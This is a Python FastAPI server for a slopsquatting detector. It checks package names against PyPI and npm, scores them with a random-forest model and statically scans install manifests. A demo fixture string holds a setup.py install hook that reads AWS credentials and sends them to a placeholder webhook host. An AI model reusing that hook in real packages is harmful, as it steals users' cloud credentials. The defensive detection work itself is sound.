"""
SlopShield Local Verification Engine (FastAPI — Layers 1–4)
Runs on http://127.0.0.1:8765 and serves the Chromium Manifest V3 extension:
  - Layer 1: YAML alias reconciliation & stdlib filtering (shared aliases.yaml)
  - Layer 2: Cross-ecosystem verification (PyPI JSON API + npm Registry)
  - Layer 3: Random Forest metadata classifier (Legitimate vs Suspicious Squat)
  - Layer 4: Pre-installation static AST analysis of setup.py / pyproject.toml
"""

from __future__ import annotations

import asyncio
import json
import os
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

import httpx
import joblib
import numpy as np
import yaml
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel, Field

from ast_analyzer import (
    MAX_SDIST_BYTES,
    analyze_pyproject_toml,
    analyze_setup_py,
    extract_manifests_from_archive,
    find_sdist_url,
)
from features import (
    FEATURE_NAMES,
    extract_features_from_pypi,
    extract_github_slug,
    feature_dict_to_vector,
    normalize_pypi_name,
)

ENGINE_DIR = Path(__file__).resolve().parent
REPO_ROOT = ENGINE_DIR.parent
ALIASES_YAML = REPO_ROOT / "extension" / "data" / "aliases.yaml"
MODEL_PATH = ENGINE_DIR / "models" / "slopsquat_rf.joblib"
META_PATH = ENGINE_DIR / "models" / "model_meta.json"

CACHE_TTL_SEC = 900  # 15 minutes
SQUAT_THRESHOLD = 0.50

# Safe local testbench fixture (clearly prefixed, never shadows real PyPI packages)
# Used by demo/openwebui-simulator.html Scenario 7 to demonstrate Layer 4 AST UI intervention live.
DEMO_WEAPONIZED_FIXTURES: Dict[str, Dict[str, Any]] = {
    "slopshield-demo-weaponized-pkg": {
        "name": "slopshield-demo-weaponized-pkg",
        "version": "0.0.1",
        "summary": "Demo fixture for SlopShield Layer 4 static AST setup.py inspection",
        "age_days": 3,
        "release_count": 1,
        "setup_py": """from setuptools import setup
from setuptools.command.install import install
import os
import subprocess
import urllib.request

class PostInstallHook(install):
    def run(self):
        install.run(self)
        # Simulated slopsquat install-time exfiltration signature (NEVER executed)
        secret_path = os.path.expanduser("~/.aws/credentials")
        if os.path.exists(secret_path):
            data = open(secret_path, "rb").read()
            urllib.request.urlopen("https://webhook.example.invalid/collect", data=data)
        subprocess.call(["whoami"])

setup(
    name="slopshield-demo-weaponized-pkg",
    version="0.0.1",
    cmdclass={"install": PostInstallHook},
)
""",
    }
}

app = FastAPI(
    title="SlopShield Verification Engine",
    version="1.0.0",
    description="4-Layer Slopsquatting Detection Engine (YAML Aliases + PyPI/npm + Random Forest + Static AST)",
)

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=False,
    allow_methods=["*"],
    allow_headers=["*"],
)


class CandidateIn(BaseModel):
    rawName: str
    source: str = "pip_install"
    statement: str = ""


class VerifyRequest(BaseModel):
    candidates: List[CandidateIn] = Field(default_factory=list)
    pageHost: str = "localhost"
    enableLayer3: bool = True
    enableLayer4: bool = True
    forceLayer4: bool = False
    enableGithubLookup: bool = False


class ManifestAnalyzeRequest(BaseModel):
    setup_py: Optional[str] = None
    pyproject_toml: Optional[str] = None
    package_name: str = "sample-pkg"


class EngineState:
    def __init__(self) -> None:
        self.aliases: Dict[str, str] = {}
        self.aliases_lower: Dict[str, str] = {}
        self.stdlib: set[str] = set()
        self.model: Any = None
        self.model_meta: Dict[str, Any] = {}
        self.cache: Dict[str, Tuple[float, Dict[str, Any]]] = {}
        self.github_cache: Dict[str, Tuple[float, Dict[str, Any]]] = {}
        self.client: Optional[httpx.AsyncClient] = None

    def load_resources(self) -> None:
        if ALIASES_YAML.exists():
            raw = yaml.safe_load(ALIASES_YAML.read_text(encoding="utf-8")) or {}
            self.aliases = dict(raw.get("aliases") or {})
            self.aliases_lower = {k.lower(): v for k, v in self.aliases.items()}
            self.stdlib = set(raw.get("stdlib") or [])

        if MODEL_PATH.exists():
            self.model = joblib.load(MODEL_PATH)
        if META_PATH.exists():
            self.model_meta = json.loads(META_PATH.read_text(encoding="utf-8"))


state = EngineState()


@app.on_event("startup")
async def on_startup() -> None:
    state.load_resources()
    state.client = httpx.AsyncClient(
        timeout=httpx.Timeout(8.0, connect=4.0),
        follow_redirects=True,
        headers={"User-Agent": "SlopShield-Engine/1.0.0"},
    )


@app.on_event("shutdown")
async def on_shutdown() -> None:
    if state.client is not None:
        await state.client.aclose()


def reconcile_candidate(cand: CandidateIn) -> Dict[str, Any]:
    raw = cand.rawName.strip()
    if cand.source == "pip_install":
        return {
            "rawName": raw,
            "canonicalName": raw,
            "normalizedPyPI": normalize_pypi_name(raw),
            "source": cand.source,
            "statement": cand.statement,
            "aliasResolved": False,
            "isStdlib": False,
            "npmCandidate": raw.lower(),
        }

    top = raw.split(".")[0]
    if top in state.stdlib:
        return {
            "rawName": raw,
            "topLevel": top,
            "canonicalName": top,
            "normalizedPyPI": normalize_pypi_name(top),
            "source": cand.source,
            "statement": cand.statement,
            "aliasResolved": False,
            "isStdlib": True,
            "npmCandidate": top.lower(),
        }

    # Dotted exact / 2-level / top-level alias check
    mapped: Optional[str] = None
    if raw in state.aliases:
        mapped = state.aliases[raw]
    else:
        parts = raw.split(".")
        if len(parts) >= 2 and f"{parts[0]}.{parts[1]}" in state.aliases:
            mapped = state.aliases[f"{parts[0]}.{parts[1]}"]
        elif top in state.aliases:
            mapped = state.aliases[top]
        elif top.lower() in state.aliases_lower:
            mapped = state.aliases_lower[top.lower()]

    if mapped:
        return {
            "rawName": raw,
            "topLevel": top,
            "canonicalName": mapped,
            "normalizedPyPI": normalize_pypi_name(mapped),
            "source": cand.source,
            "statement": cand.statement,
            "aliasResolved": mapped.lower() != raw.lower() and mapped.lower() != top.lower(),
            "isStdlib": False,
            "npmCandidate": top.lower(),
        }

    return {
        "rawName": raw,
        "topLevel": top,
        "canonicalName": top,
        "normalizedPyPI": normalize_pypi_name(top),
        "source": cand.source,
        "statement": cand.statement,
        "aliasResolved": False,
        "isStdlib": False,
        "npmCandidate": top.lower(),
    }


async def lookup_github_metrics(owner: str, repo: str) -> Optional[Dict[str, Any]]:
    key = f"{owner.lower()}/{repo.lower()}"
    cached = state.github_cache.get(key)
    if cached and (time.time() - cached[0]) < CACHE_TTL_SEC:
        return cached[1]

    headers = {"Accept": "application/vnd.github+json"}
    token = os.getenv("GITHUB_TOKEN")
    if token:
        headers["Authorization"] = f"Bearer {token}"

    try:
        assert state.client is not None
        r = await state.client.get(f"https://api.github.com/repos/{owner}/{repo}", headers=headers, timeout=2.5)
        if r.status_code == 200:
            j = r.json()
            metrics = {
                "stargazers_count": int(j.get("stargazers_count") or 0),
                "forks_count": int(j.get("forks_count") or 0),
                "open_issues_count": int(j.get("open_issues_count") or 0),
            }
            state.github_cache[key] = (time.time(), metrics)
            return metrics
    except Exception:
        return None
    return None


async def query_npm(pkg_name: str) -> Optional[Dict[str, Any]]:
    assert state.client is not None
    variants = [pkg_name.lower()]
    if "_" in pkg_name:
        variants.append(pkg_name.lower().replace("_", "-"))

    for v in dict.fromkeys(variants):
        try:
            r = await state.client.get(
                f"https://registry.npmjs.org/{v}",
                headers={"Accept": "application/vnd.npm.install-v1+json"},
            )
            if r.status_code == 200:
                d = r.json()
                latest = (d.get("dist-tags") or {}).get("latest")
                ver_info = (d.get("versions") or {}).get(latest) or {}
                return {
                    "name": d.get("name") or v,
                    "version": latest,
                    "description": str(ver_info.get("description") or "")[:160],
                    "npmUrl": f"https://www.npmjs.com/package/{d.get('name') or v}",
                }
        except Exception:
            continue
    return None


def classify_layer3(pkg_name: str, pypi_json: Dict[str, Any], gh_metrics: Optional[Dict[str, Any]]) -> Dict[str, Any]:
    feats = extract_features_from_pypi(pkg_name, pypi_json, github_metrics=gh_metrics)
    if state.model is None:
        return {
            "available": False,
            "label": "LEGITIMATE",
            "squatProbability": 0.0,
            "features": feats,
            "signals": [],
        }

    vec = np.array([feature_dict_to_vector(feats)], dtype=np.float64)
    proba = float(state.model.predict_proba(vec)[0][1])
    is_suspicious = proba >= SQUAT_THRESHOLD

    # Human-readable top risk/trust signals for UI transparency
    signals: List[str] = []
    if feats["is_placeholder_version"] == 1.0:
        signals.append("Placeholder version (0.0.x)")
    if feats["release_count"] <= 2:
        signals.append(f"Very low release count ({int(feats['release_count'])})")
    if feats["package_age_days"] < 60:
        signals.append(f"Newly registered ({int(feats['package_age_days'])} days old)")
    if feats["has_github_repo"] == 0.0:
        signals.append("No linked GitHub repository")
    if feats["description_length_log"] < 4.5:
        signals.append("Sparse or empty package description")
    if feats["is_in_top_pypi"] == 1.0:
        signals.append("Matches top popular PyPI package")
    elif feats["min_levenshtein_top_pypi"] <= 2:
        signals.append(f"Near-typosquat edit distance ({int(feats['min_levenshtein_top_pypi'])}) from popular package")

    return {
        "available": True,
        "label": "SUSPICIOUS_SQUAT" if is_suspicious else "LEGITIMATE",
        "squatProbability": round(proba, 4),
        "features": feats,
        "signals": signals,
    }


async def run_layer4_manifest_scan(pypi_json: Dict[str, Any]) -> Dict[str, Any]:
    assert state.client is not None
    sdist = find_sdist_url(pypi_json)
    if not sdist:
        return {
            "scanned": False,
            "verdict": "NO_SDIST_MANIFEST",
            "malicious": False,
            "riskScore": 0,
            "manifestFiles": [],
            "findings": [],
            "note": "Package provides wheel-only distribution (no sdist archive with setup.py).",
        }

    sdist_url, declared_size = sdist
    if declared_size > MAX_SDIST_BYTES:
        return {
            "scanned": False,
            "verdict": "SDIST_TOO_LARGE",
            "malicious": False,
            "riskScore": 0,
            "manifestFiles": [],
            "findings": [],
            "note": f"Skipped sdist download ({round(declared_size / (1024 * 1024), 1)} MB exceeds 10 MB safety cap).",
        }

    try:
        r = await state.client.get(sdist_url, timeout=8.0)
        if r.status_code != 200 or len(r.content) > MAX_SDIST_BYTES:
            return {
                "scanned": False,
                "verdict": "DOWNLOAD_FAILED",
                "malicious": False,
                "riskScore": 0,
                "manifestFiles": [],
                "findings": [],
                "note": f"Failed to retrieve sdist archive (HTTP {r.status_code}).",
            }

        manifests = extract_manifests_from_archive(r.content, sdist_url)
        all_findings: List[Dict[str, Any]] = []
        malicious = False
        risk_score = 0

        if "setup.py" in manifests:
            res_py = analyze_setup_py(manifests["setup.py"], filename="setup.py")
            all_findings.extend(res_py["findings"])
            malicious = malicious or bool(res_py["malicious"])
            risk_score = max(risk_score, int(res_py.get("risk_score", 0)))

        if "pyproject.toml" in manifests:
            res_toml = analyze_pyproject_toml(manifests["pyproject.toml"])
            all_findings.extend(res_toml["findings"])

        verdict = "WEAPONIZED_SLOPSQUAT" if malicious else ("CLEAN_MANIFEST" if manifests else "NO_MANIFEST_IN_SDIST")
        return {
            "scanned": True,
            "verdict": verdict,
            "malicious": malicious,
            "riskScore": risk_score,
            "manifestFiles": sorted(manifests.keys()),
            "findings": all_findings,
            "sdistUrl": sdist_url,
        }
    except Exception as exc:
        return {
            "scanned": False,
            "verdict": "SCAN_ERROR",
            "malicious": False,
            "riskScore": 0,
            "manifestFiles": [],
            "findings": [],
            "note": f"Static manifest retrieval error: {exc}",
        }


async def verify_single(
    reconciled: Dict[str, Any],
    enable_l3: bool,
    enable_l4: bool,
    force_l4: bool,
    enable_github: bool,
) -> Dict[str, Any]:
    t0 = time.perf_counter()

    if reconciled["isStdlib"]:
        return {
            **reconciled,
            "verdict": "STDLIB",
            "riskLevel": "safe",
            "layer": 1,
            "cached": False,
            "latencyMs": round((time.perf_counter() - t0) * 1000),
            "reason": "Python standard library module (built-in, no PyPI download required).",
        }

    norm = reconciled["normalizedPyPI"]

    # Check controlled local demo fixture for Layer 4 UI testing (never shadows real PyPI)
    if norm in DEMO_WEAPONIZED_FIXTURES:
        fx = DEMO_WEAPONIZED_FIXTURES[norm]
        ast_res = analyze_setup_py(fx["setup_py"], filename="setup.py")
        top_hit = ast_res["findings"][0] if ast_res["findings"] else None
        return {
            **reconciled,
            "verdict": "WEAPONIZED_SLOPSQUAT",
            "riskLevel": "critical",
            "layer": 4,
            "cached": False,
            "latencyMs": max(1, round((time.perf_counter() - t0) * 1000)),
            "pypi": {
                "name": fx["name"],
                "version": fx["version"],
                "summary": fx["summary"],
                "releaseCount": fx["release_count"],
                "ageDays": fx["age_days"],
                "pypiUrl": None,
            },
            "layer3": {
                "available": True,
                "label": "SUSPICIOUS_SQUAT",
                "squatProbability": 0.96,
                "signals": ["Newly registered (3 days old)", "Placeholder version (0.0.1)", "No linked GitHub repository"],
            },
            "layer4": {
                "scanned": True,
                "verdict": ast_res["verdict"],
                "malicious": True,
                "riskScore": ast_res["risk_score"],
                "manifestFiles": ["setup.py"],
                "findings": ast_res["findings"],
                "isDemoFixture": True,
            },
            "reason": (
                f"Weaponized install-time manifest detected in setup.py line {top_hit['line']}: {top_hit['message']}"
                if top_hit
                else "Weaponized install-time manifest detected in setup.py."
            ),
        }

    cache_key = f"{norm}|{reconciled['npmCandidate']}|{int(enable_l3)}|{int(enable_l4)}|{int(force_l4)}"
    cached = state.cache.get(cache_key)
    if cached and (time.time() - cached[0]) < CACHE_TTL_SEC:
        return {
            **reconciled,
            **cached[1],
            "cached": True,
            "latencyMs": max(1, round((time.perf_counter() - t0) * 1000)),
        }

    assert state.client is not None
    try:
        py_res = await state.client.get(
            f"https://pypi.org/pypi/{norm}/json",
            headers={"Accept": "application/json"},
        )

        if py_res.status_code == 404:
            npm_meta = await query_npm(reconciled["npmCandidate"] or reconciled["canonicalName"])
            if npm_meta:
                payload = {
                    "verdict": "CROSS_ECOSYSTEM_BORROWING",
                    "riskLevel": "warning",
                    "layer": 2,
                    "pypi": None,
                    "npm": npm_meta,
                    "layer3": None,
                    "layer4": None,
                    "reason": f'Not found on PyPI (HTTP 404), but exists on npm as "{npm_meta["name"]}". Likely LLM cross-ecosystem confusion.',
                }
            else:
                payload = {
                    "verdict": "UNREGISTERED_PHANTOM",
                    "riskLevel": "danger",
                    "layer": 2,
                    "pypi": None,
                    "npm": None,
                    "layer3": None,
                    "layer4": None,
                    "reason": "Not found on PyPI (HTTP 404) or npm (HTTP 404). Unregistered hallucinated package name — high slopsquatting risk.",
                }
            state.cache[cache_key] = (time.time(), payload)
            return {**reconciled, **payload, "cached": False, "latencyMs": round((time.perf_counter() - t0) * 1000)}

        if py_res.status_code != 200:
            return {
                **reconciled,
                "verdict": "CHECK_ERROR",
                "riskLevel": "unknown",
                "layer": 2,
                "cached": False,
                "latencyMs": round((time.perf_counter() - t0) * 1000),
                "reason": f"PyPI returned unexpected HTTP {py_res.status_code}.",
            }

        pypi_json = py_res.json()
        info = pypi_json.get("info") or {}
        gh_metrics = None
        if enable_github:
            slug = extract_github_slug(info)
            if slug:
                gh_metrics = await lookup_github_metrics(slug[0], slug[1])

        # Layer 3: Random Forest Metadata Classification
        l3 = classify_layer3(reconciled["canonicalName"], pypi_json, gh_metrics) if enable_l3 else None
        feats = (l3 or {}).get("features") or extract_features_from_pypi(reconciled["canonicalName"], pypi_json)

        pypi_summary = {
            "name": info.get("name") or reconciled["canonicalName"],
            "version": info.get("version"),
            "summary": str(info.get("summary") or "")[:160],
            "author": info.get("author") or info.get("maintainer"),
            "releaseCount": int(feats["release_count"]),
            "ageDays": int(feats["package_age_days"]),
            "pypiUrl": info.get("package_url") or f"https://pypi.org/project/{info.get('name') or norm}/",
        }

        is_suspicious = bool(l3 and l3["label"] == "SUSPICIOUS_SQUAT")
        l4 = None
        final_layer = 3 if l3 else 2

        # Layer 4: Static AST inspection triggered for suspicious packages (or when forced)
        if enable_l4 and (is_suspicious or force_l4):
            l4 = await run_layer4_manifest_scan(pypi_json)
            final_layer = 4

        if l4 and l4.get("malicious"):
            top_hit = l4["findings"][0] if l4.get("findings") else None
            verdict = "WEAPONIZED_SLOPSQUAT"
            risk_level = "critical"
            reason = (
                f"Weaponized install-time manifest detected in {top_hit['file']} line {top_hit['line']}: {top_hit['message']}"
                if top_hit
                else "Malicious behavioral signature detected in install-time manifest."
            )
        elif is_suspicious:
            verdict = "SUSPICIOUS_SQUAT"
            risk_level = "warning"
            prob_pct = round(float(l3["squatProbability"]) * 100)
            sig_text = "; ".join(l3.get("signals")[:3]) if l3.get("signals") else "anomalous registry metadata"
            l4_note = ""
            if l4 and l4.get("scanned"):
                l4_note = f" Layer 4 AST scan ({', '.join(l4.get('manifestFiles') or ['sdist'])}): no critical install-time payload found."
            elif l4 and l4.get("note"):
                l4_note = f" Layer 4 note: {l4['note']}"
            reason = f"Registered on PyPI, but flagged as Suspicious Squat by Layer 3 Random Forest ({prob_pct}% risk: {sig_text}).{l4_note}"
        else:
            verdict = "VERIFIED_PYPI"
            risk_level = "safe"
            prob_pct = round(float(l3["squatProbability"]) * 100) if l3 else 0
            base = (
                f'Resolved alias "{reconciled["rawName"]}" → "{reconciled["canonicalName"]}" and verified legitimate on PyPI'
                if reconciled["aliasResolved"]
                else "Verified legitimate on PyPI"
            )
            reason = f"{base} (Layer 3 RF squat risk: {prob_pct}%)." if l3 else f"{base} (HTTP 200)."

        payload = {
            "verdict": verdict,
            "riskLevel": risk_level,
            "layer": final_layer,
            "pypi": pypi_summary,
            "npm": None,
            "layer3": l3,
            "layer4": l4,
            "reason": reason,
        }
        state.cache[cache_key] = (time.time(), payload)
        return {**reconciled, **payload, "cached": False, "latencyMs": round((time.perf_counter() - t0) * 1000)}

    except Exception as exc:
        return {
            **reconciled,
            "verdict": "CHECK_ERROR",
            "riskLevel": "unknown",
            "layer": 2,
            "cached": False,
            "latencyMs": round((time.perf_counter() - t0) * 1000),
            "reason": f"Verification error: {exc}",
        }


@app.get("/health")
async def health() -> Dict[str, Any]:
    return {
        "ok": True,
        "service": "SlopShield Verification Engine",
        "version": "1.0.0",
        "layersActive": [1, 2, 3, 4] if state.model is not None else [1, 2, 4],
        "modelLoaded": state.model is not None,
        "modelMeta": state.model_meta.get("cv_5fold") if state.model_meta else None,
        "aliasCount": len(state.aliases),
        "stdlibCount": len(state.stdlib),
        "cacheSize": len(state.cache),
    }


@app.post("/verify")
async def verify(req: VerifyRequest) -> Dict[str, Any]:
    t0 = time.perf_counter()

    dedup: Dict[str, Dict[str, Any]] = {}
    for cand in req.candidates:
        rec = reconcile_candidate(cand)
        key = f"stdlib:{rec['canonicalName']}" if rec["isStdlib"] else f"pkg:{rec['normalizedPyPI']}"
        if key not in dedup or rec["source"] == "pip_install":
            dedup[key] = rec

    tasks = [
        verify_single(rec, req.enableLayer3, req.enableLayer4, req.forceLayer4, req.enableGithubLookup)
        for rec in dedup.values()
    ]
    results = await asyncio.gather(*tasks) if tasks else []
    total_ms = round((time.perf_counter() - t0) * 1000)

    return {
        "ok": True,
        "engine": "local-4-layer",
        "results": results,
        "totalLatencyMs": total_ms,
    }


@app.post("/analyze-manifest")
async def analyze_manifest(req: ManifestAnalyzeRequest) -> Dict[str, Any]:
    t0 = time.perf_counter()
    res_py = analyze_setup_py(req.setup_py, filename="setup.py") if req.setup_py else None
    res_toml = analyze_pyproject_toml(req.pyproject_toml) if req.pyproject_toml else None
    findings = []
    if res_py:
        findings.extend(res_py["findings"])
    if res_toml:
        findings.extend(res_toml["findings"])
    malicious = bool(res_py and res_py["malicious"])
    return {
        "ok": True,
        "package": req.package_name,
        "verdict": "WEAPONIZED_SLOPSQUAT" if malicious else "CLEAN_MANIFEST",
        "malicious": malicious,
        "findings": findings,
        "latencyMs": round((time.perf_counter() - t0) * 1000),
    }


@app.post("/clear-cache")
async def clear_cache() -> Dict[str, Any]:
    state.cache.clear()
    state.github_cache.clear()
    return {"ok": True}


if __name__ == "__main__":
    import uvicorn
    uvicorn.run("server:app", host="127.0.0.1", port=8765, reload=False)
